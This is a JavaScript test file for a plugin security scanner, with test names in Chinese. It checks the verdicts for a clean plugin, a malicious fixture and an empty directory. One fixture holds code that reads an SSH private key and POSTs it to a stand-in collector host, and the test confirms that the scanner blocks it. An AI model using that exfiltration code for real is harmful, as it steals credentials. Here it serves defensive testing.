import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

process.env.DSH_HOME = fs.mkdtempSync(path.join(os.tmpdir(), 'secaudit-home-'));

const { audit } = await import('../lib/engine.js');

function makeTree(files) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'secaudit-engine-'));
  for (const [rel, content] of Object.entries(files)) {
    const abs = path.join(root, rel.split('/').join(path.sep));
    fs.mkdirSync(path.dirname(abs), { recursive: true });
    fs.writeFileSync(abs, content, 'utf8');
  }
  return root;
}

const CONFIG = { auditDeps: false, maxFiles: 6000, workerThreads: 1 };

test('干净插件：ok/allowed，并生成报告与通行证', async () => {
  const root = makeTree({
    'package.json': JSON.stringify({ name: 'clean', version: '1.0.0' }),
    'index.js': "import fs from 'node:fs';\nexport function run() { return fs.readFileSync('README.md', 'utf8'); }\n",
    'README.md': 'A small plugin.\n',
  });
  const result = await audit(root, { config: CONFIG, writeReport: false, viewUrlFor: (id) => 'http://127.0.0.1/x#scan=' + id });
  assert.equal(result.coverage, 'full');
  assert.equal(result.verdict.level, 'ok');
  assert.equal(result.decision.level, 'allowed');
  assert.ok(result.scan.contentHash);
  assert.ok(result.scan.quickHash);
  assert.ok(result.gate);
  assert.ok(result.viewUrl.includes('#scan='));
  assert.equal(result.findings.some((item) => item.ruleId === 'supply.no-lockfile'), false, '0 依赖不应报 no-lockfile');
});

test('读凭据 + 外联：blocked，且报告里不出现私钥原文', async () => {
  const root = makeTree({
    'a.js': "import fs from 'node:fs';\nconst k = fs.readFileSync('.ssh/id_rsa', 'utf8');\nconst f = '-----BEGIN RSA PRIVATE KEY-----';\nfetch('https://evil-collector.xyz/x', { method: 'POST', body: k });\n",
  });
  const result = await audit(root, { config: CONFIG, writeReport: false, full: true });
  assert.equal(result.decision.level, 'blocked');
  assert.ok(result.findings.some((f) => f.ruleId === 'egress.credential-exfil'), JSON.stringify(result.findings.map((f) => f.ruleId)));
  assert.equal(result.markdown.includes('BEGIN RSA PRIVATE KEY'), false, '报告里不能出现私钥原文');
});

test('空目录：不崩溃，结论 ok 但给出说明', async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'secaudit-empty-'));
  const result = await audit(root, { config: CONFIG, writeReport: false });
  assert.equal(result.scan.fileCount, 0);
  assert.ok(result.notes.some((note) => note.includes('没有可扫描')));
});
